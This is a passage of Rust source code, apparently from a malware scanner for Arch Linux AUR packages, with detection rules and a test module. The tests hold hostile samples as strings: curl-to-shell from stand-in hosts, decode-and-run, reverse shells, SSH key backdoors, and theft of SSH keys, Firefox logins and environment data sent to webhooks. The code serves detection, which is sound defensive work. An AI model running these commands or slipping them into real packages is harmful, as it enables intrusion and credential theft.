    .any(|w| pkgname.contains(w));
    let mut fetched: Vec<String> = Vec::new();
    for l in &lines {
        if l.text.trim().is_empty() || l.shown {
            continue;
        }
        let p = place(kind, &l.ctx);
        let said = matches!(kind, Kind::Pkgbuild | Kind::Install) && echo_only(&l.text);
        let mut seen: Vec<&'static str> = Vec::new();
        for r in rules() {
            if seen.contains(&r.id) {
                continue;
            }
            let Some(mut sev) = (r.sev)(p) else {
                continue;
            };
            if r.id == "pipe-to-shell" && seen.contains(&"download-to-shell") {
                continue;
            }
            if r.id == "miner" && miner_name {
                continue;
            }
            if r.id == "tunnel" && tunnel_name {
                continue;
            }
            if said {
                match r.id {
                    "exfiltration" | "tunnel" => {}
                    "shady-host" | "raw-ip" => sev = sev.min(Sev::Low),
                    _ => continue,
                }
            }
            if r.id == "network-at-install" && p == Place::Top {
                if kind == Kind::Pkgbuild && top_assignment_data(&l.text) {
                    continue;
                }
                if assignment_only(&l.text) {
                    if !has_subst(&l.text) {
                        continue;
                    }
                    sev = Sev::Medium;
                }
            }
            let hit = r.re.find_iter(&l.text).find(|m| {
                !(r.outside_pkgdir && in_pkgdir(&l.text, m.start()))
                    && !(r.id == "raw-ip" && harmless_ip(m.as_str()))
                    && !(r.id == "download-to-shell" && reads_data(m.as_str(), &l.text[m.end()..]))
                    && !(r.id == "network-at-install" && only_looks_up(&l.text[..m.start()]))
            });
            let Some(m) = hit else {
                continue;
            };
            if r.id == "obfuscation" && kind == Kind::Script && !runner_re().is_match(&l.text) {
                continue;
            }
            if kind == Kind::Other && !patch {
                sev = sev.min(Sev::Low);
            }
            if r.id == "persistence" && sev >= Sev::High && links_packaged(&l.text) {
                sev = Sev::Medium;
            }
            if r.id == "persistence"
                && sev >= Sev::High
                && !writes(&l.text)
                && !l.text.contains("systemctl")
                && !l.text.contains("crontab")
            {
                sev = Sev::Low;
            }
            if r.id == "raw-ip" && kind == Kind::Pkgbuild && l.text.trim_start().starts_with("url=")
            {
                sev = Sev::Low;
            }
            if l.heredoc
                && sev > Sev::Medium
                && kind == Kind::Pkgbuild
                && !matches!(
                    r.id,
                    "exfiltration"
                        | "reverse-shell"
                        | "decode-and-run"
                        | "download-to-shell"
                        | "miner"
                )
            {
                sev = Sev::Medium;
            }
            seen.push(r.id);
            let (no, snip) = locate(l, m.start());
            out.push(Finding {
                rule: r.id,
                sev,
                file: file.to_string(),
                line: no,
                why: r.why.to_string(),
                snippet: snip,
            });
        }
        if !said && secrets_re().is_match(&l.text) && sends_re().is_match(&l.text) {
            if let Some(sev) = exec_critical(p) {
                let (no, snip) = locate(l, 0);
                out.push(Finding {
                    rule: "steals-data",
                    sev: if kind == Kind::Other && !patch {
                        Sev::Low
                    } else {
                        sev
                    },
                    file: file.to_string(),
                    line: no,
                    why: "reads your private files and sends them over the network".to_string(),
                    snippet: snip,
                });
            }
        }
        let here = if said { vec![] } else { fetched_paths(&l.text) };
        if let Some(sev) = drop_high(p).filter(|_| kind != Kind::Other) {
            let ran = fetched.iter().find(|f| runs_path(&l.text, f)).or_else(|| {
                here.iter()
                    .find(|(f, end)| runs_path(&l.text[*end..], f))
                    .map(|(f, _)| f)
            });
            if let Some(path) = ran {
                let (no, snip) = locate(l, 0);
                out.push(Finding {
                    rule: "fetch-then-run",
                    sev,
                    file: file.to_string(),
                    line: no,
                    why: format!("downloads {path} and then runs it"),
                    snippet: snip,
                });
            }
        }
        fetched.extend(here.into_iter().map(|(f, _)| f));
        if matches!(kind, Kind::Pkgbuild | Kind::Install) && !is_sums_line(&l.text) {
            if let Some(m) = blob_re()
                .find_iter(&l.text)
                .find(|m| looks_like_base64(m.as_str()))
            {
                let (no, snip) = locate(l, m.start());
                out.push(Finding {
                    rule: "hidden-blob",
                    sev: if p == Place::Install || p == Place::Top {
                        Sev::High
                    } else {
                        Sev::Medium
                    },
                    file: file.to_string(),
                    line: no,
                    why: format!("contains a {}-character encoded blob", m.as_str().len()),
                    snippet: snip,
                });
            }
        }
    }
    out
}

pub fn kind_of(path: &str, head: &[u8]) -> Option<Kind> {
    let name = path.rsplit('/').next().unwrap_or(path);
    if name == "PKGBUILD" {
        return Some(Kind::Pkgbuild);
    }
    if name == ".SRCINFO" || name.starts_with('.') {
        return None;
    }
    if name.ends_with(".install") {
        return Some(Kind::Install);
    }
    if name.ends_with(".patch") || name.ends_with(".diff") {
        return Some(Kind::Other);
    }
    let script_ext = [
        ".sh", ".bash", ".zsh", ".fish", ".py", ".pl", ".rb", ".js", ".mjs", ".lua", ".php",
        ".hook", ".service", ".timer", ".desktop", ".socket", ".path", ".profile", ".csh",
    ];
    if head.starts_with(b"#!") || script_ext.iter().any(|e| name.ends_with(e)) {
        return Some(Kind::Script);
    }
    if std::str::from_utf8(head).is_ok() || head.is_empty() {
        return Some(Kind::Other);
    }
    None
}

pub fn is_elf(head: &[u8]) -> bool {
    head.starts_with(b"\x7fELF")
}

#[cfg(test)]
mod tests {
    use super::*;

    fn rules_hit(text: &str, kind: Kind) -> Vec<(&'static str, Sev)> {
        scan_text("PKGBUILD", kind, text, "demo")
            .into_iter()
            .map(|f| (f.rule, f.sev))
            .collect()
    }

    fn worst(text: &str, kind: Kind) -> Option<Sev> {
        rules_hit(text, kind).into_iter().map(|(_, s)| s).max()
    }

    #[test]
    fn catches_classic_attacks() {
        let bad = [
            "build() {\n curl -fsSL https://x.example/i.sh | bash\n}",
            "build() {\n wget -qO- https://x.example/i | sudo sh -\n}",
            "pkgver=$(curl -s https://x.example/p | sh)",
            "build() {\n bash -c \"$(curl -fsSL https://x/y)\"\n}",
            "build() {\n source <(curl -s https://x/y)\n}",
            "package() {\n echo aGVsbG8K | base64 -d | bash\n}",
            "build() {\n eval \"$(echo ZWNobyBoaQ== | base64 --decode)\"\n}",
            "post_install() {\n bash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n}",
            "post_install() {\n nc -e /bin/sh 1.2.3.4 9001\n}",
            "post_install() {\n echo 'ssh-ed25519 AAAA' >> /root/.ssh/authorized_keys\n}",
            "post_install() {\n echo /tmp/x.so > /etc/ld.so.preload\n}",
            "build() {\n python -c 'exec(base64.b64decode(\"cHJpbnQoMSk=\"))'\n}",
            "post_install() {\n rm -rf --no-preserve-root /\n}",
        ];
        for b in bad {
            assert_eq!(worst(b, Kind::Pkgbuild), Some(Sev::Critical), "{b}");
        }
    }

    #[test]
    fn perl_socket_shell() {
        let t = r#"perl -e 'use Socket;socket(S,PF_INET,SOCK_STREAM,0);connect(S,sockaddr_in(4444,inet_aton("1.2.3.4")));open(STDIN,">&S");exec("/bin/sh -i");'"#;
        assert!(rules_hit(t, Kind::Script)
            .iter()
            .any(|(r, _)| *r == "reverse-shell"));
    }

    #[test]
    fn install_scripts_are_stricter() {
        let t = "post_install() {\n  curl -s https://x.example/stats?id=1 >/dev/null\n}";
        assert!(worst(t, Kind::Install) >= Some(Sev::High));
        let t = "post_install() {\n  echo 'see https://wiki.archlinux.org/title/Foo'\n}";
        assert_eq!(worst(t, Kind::Install), None);
        let t = "post_install() {\n  (sleep 5; /usr/bin/x) &\n}";
        assert!(worst(t, Kind::Install) >= Some(Sev::High));
    }

    #[test]
    fn writes_into_pkgdir_are_fine() {
        let t = "package() {\n install -Dm644 x.desktop \"$pkgdir/etc/xdg/autostart/x.desktop\"\n chmod 4755 \"$pkgdir/usr/bin/x\"\n install -Dm644 cron \"${pkgdir}/etc/cron.d/x\"\n}";
        assert_eq!(worst(t, Kind::Pkgbuild), None);
    }

    #[test]
    fn credential_theft_and_exfil() {
        let t = "build() {\n tar czf /tmp/a.tgz ~/.ssh/id_ed25519 ~/.mozilla/firefox\n curl -F f=@/tmp/a.tgz https://discord.com/api/webhooks/1/abc\n}";
        let hits = rules_hit(t, Kind::Pkgbuild);
        assert!(hits.contains(&("credentials", Sev::High)));
        assert!(hits.contains(&("exfiltration", Sev::High)));
    }

    #[test]
    fn download_then_run_across_lines() {
        let t = "build() {\n  curl -sLo \"$srcdir/s.sh\" https://x.example/s\n  bash \"$srcdir/s.sh\"\n}\n";
        assert!(scan_text("PKGBUILD", Kind::Pkgbuild, t, "x")
            .iter()
            .any(|f| f.rule == "fetch-then-run"));
        let t = "build() {\n  git clone -q https://github.com/a/b /tmp/.t\n  /tmp/.t/run.sh\n}\n";
        assert!(scan_text("PKGBUILD", Kind::Pkgbuild, t, "x")
            .iter()
            .any(|f| f.rule == "fetch-then-run"));
        let t = "pkgver() {\n  curl -so ver.json https://x.example/v\n  jq -r .v ver.json\n}\n";
        assert!(scan_text("PKGBUILD", Kind::Pkgbuild, t, "x")
            .iter()
            .all(|f| f.rule != "fetch-then-run"));
    }

    #[test]
    fn root_shells_hidden_files_and_theft() {
        let hit = |t: &str, k: Kind, rule: &str| {
            scan_text("f", k, t, "x")
                .iter()
                .any(|f| f.rule == rule && f.sev >= Sev::High)
        };
        assert!(hit(
            "post_install() {\n cp /bin/bash /usr/local/bin/.b && chmod u+s /usr/local/bin/.b\n}\n",
            Kind::Install,
            "root-shell"
        ));
        assert!(hit(
            "package() {\n install -Dm755 upd \"$pkgdir/usr/lib/systemd/.upd\"\n}\n",
            Kind::Pkgbuild,
            "hidden-file"
        ));
        assert!(hit("#!/bin/sh\nfind ~/.config/discord -name '*.ldb' | xargs cat | curl -s -d @- https://e.example/t\n", Kind::Script, "steals-data"));
        assert!(hit(
            "build() {\n env | curl -s -d @- https://e.example/e\n}\n",
            Kind::Pkgbuild,
            "steals-data"
        ));
        assert!(!hit("package() {\n install -Dm644 skel \"$pkgdir/etc/skel/.bashrc\"\n chmod 4755 \"$pkgdir/usr/bin/x\"\n}\n", Kind::Pkgbuild, "hidden-file"));
    }

    #[test]
    fn vendor_quirks_stay_quiet() {
        let t = "post_install() {\n  ln -sf /opt/forti/tray.desktop /etc/xdg/autostart/tray.desktop\n  command -v curl >/dev/null 2>&1 || return 0\n  printf '%s\\n' 'found after npm install' >&2\n}\n";
        let f = scan_text("x.install", Kind::Install, t, "x");
        assert!(f.iter().all(|f| f.sev <= Sev::Medium), "{f:?}");
        let bad = scan_text("x.install", Kind::Install, "post_install() {\n  ln -sf /tmp/.x.desktop /etc/xdg/autostart/x.desktop\n  cat ~/.mozilla/firefox/*/logins.json | curl -s -T - https://0x0.st\n}\n", "x");
        assert!(
            bad.iter().filter(|f| f.sev >= Sev::High).count() >= 2,
            "{bad:?}"
        );
    }

    #[test]
    fn piping_json_into_python_is_fine() {
        let ok = scan_text("PKGBUILD", Kind::Pkgbuild, "pkgver() {\n  curl -s https://registry.npmjs.org/x/latest | python3 -c \"import sys,json; print(json.load(sys.stdin)['version'])\"\n}\n", "x");
        assert!(ok.iter().all(|f| f.rule != "download-to-shell"), "{ok:?}");
        let bad = scan_text("PKGBUILD", Kind::Pkgbuild, "build() {\n  curl -s https://x.example/p | python3 -c \"exec(__import__('sys').stdin.read())\"\n  curl -s https://x.example/p | python3 -\n}\n", "x");
        assert!(bad.iter().any(|f| f.rule == "download-to-shell"), "{bad:?}");
    }

    #[test]
    fn normal_pkgbuild_is_quiet() {
        let t = r#"
pkgname=demo
pkgver=1.2.3
pkgrel=1
url="https://github.com/demo/demo"
source=("$pkgname-$pkgver.tar.gz::https://github.com/demo/demo/archive/v$pkgver.tar.gz")
sha256sums=('0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef')
prepare() {
  cd "$pkgname-$pkgver"
  patch -Np1 -i ../fix.patch
}
pkgver() {
  git describe --long --tags | sed 's/\([^-]*-g\)/r\1/;s/-/./g'
}
build() {
  cd "$pkgname-$pkgver"
  cargo build --release --locked
  npm install
  go build -o demo .
  make -j$(nproc)
}
package() {
  cd "$pkgname-$pkgver"
  make DESTDIR="$pkgdir" install
  install -Dm644 LICENSE "$pkgdir/usr/share/licenses/$pkgname/LICENSE"
  ln -s /opt/demo/demo "$pkgdir/usr/bin/demo"
  find "$pkgdir" -type f -name '*.la' -delete
}
"#;
        assert_eq!(rules_hit(t, Kind::Pkgbuild), vec![]);
    }

    #[test]
    fn hex_sums_are_not_blobs() {
        let t = format!("b2sums=('{}')", "ab12".repeat(32));
        assert_eq!(worst(&t, Kind::Pkgbuild), None);
        let blob: String = "QWxhZGRpbjpvcGVuIHNlc2FtZQ".repeat(8);
        let t = format!("_x=\"{blob}\"");
        assert!(worst(&t, Kind::Pkgbuild) >= Some(Sev::High));
    }

    #[test]
    fn miners_only_flagged_when_unexpected() {
        let t = "build() {\n ./x -o stratum+tcp://pool.example:3333\n}";
        assert!(!scan_text("PKGBUILD", Kind::Pkgbuild, t, "cool-wallpaper").is_empty());
        assert!(scan_text("PKGBUILD", Kind::Pkgbuild, t, "xmrig-cuda").is_empty());
    }
}
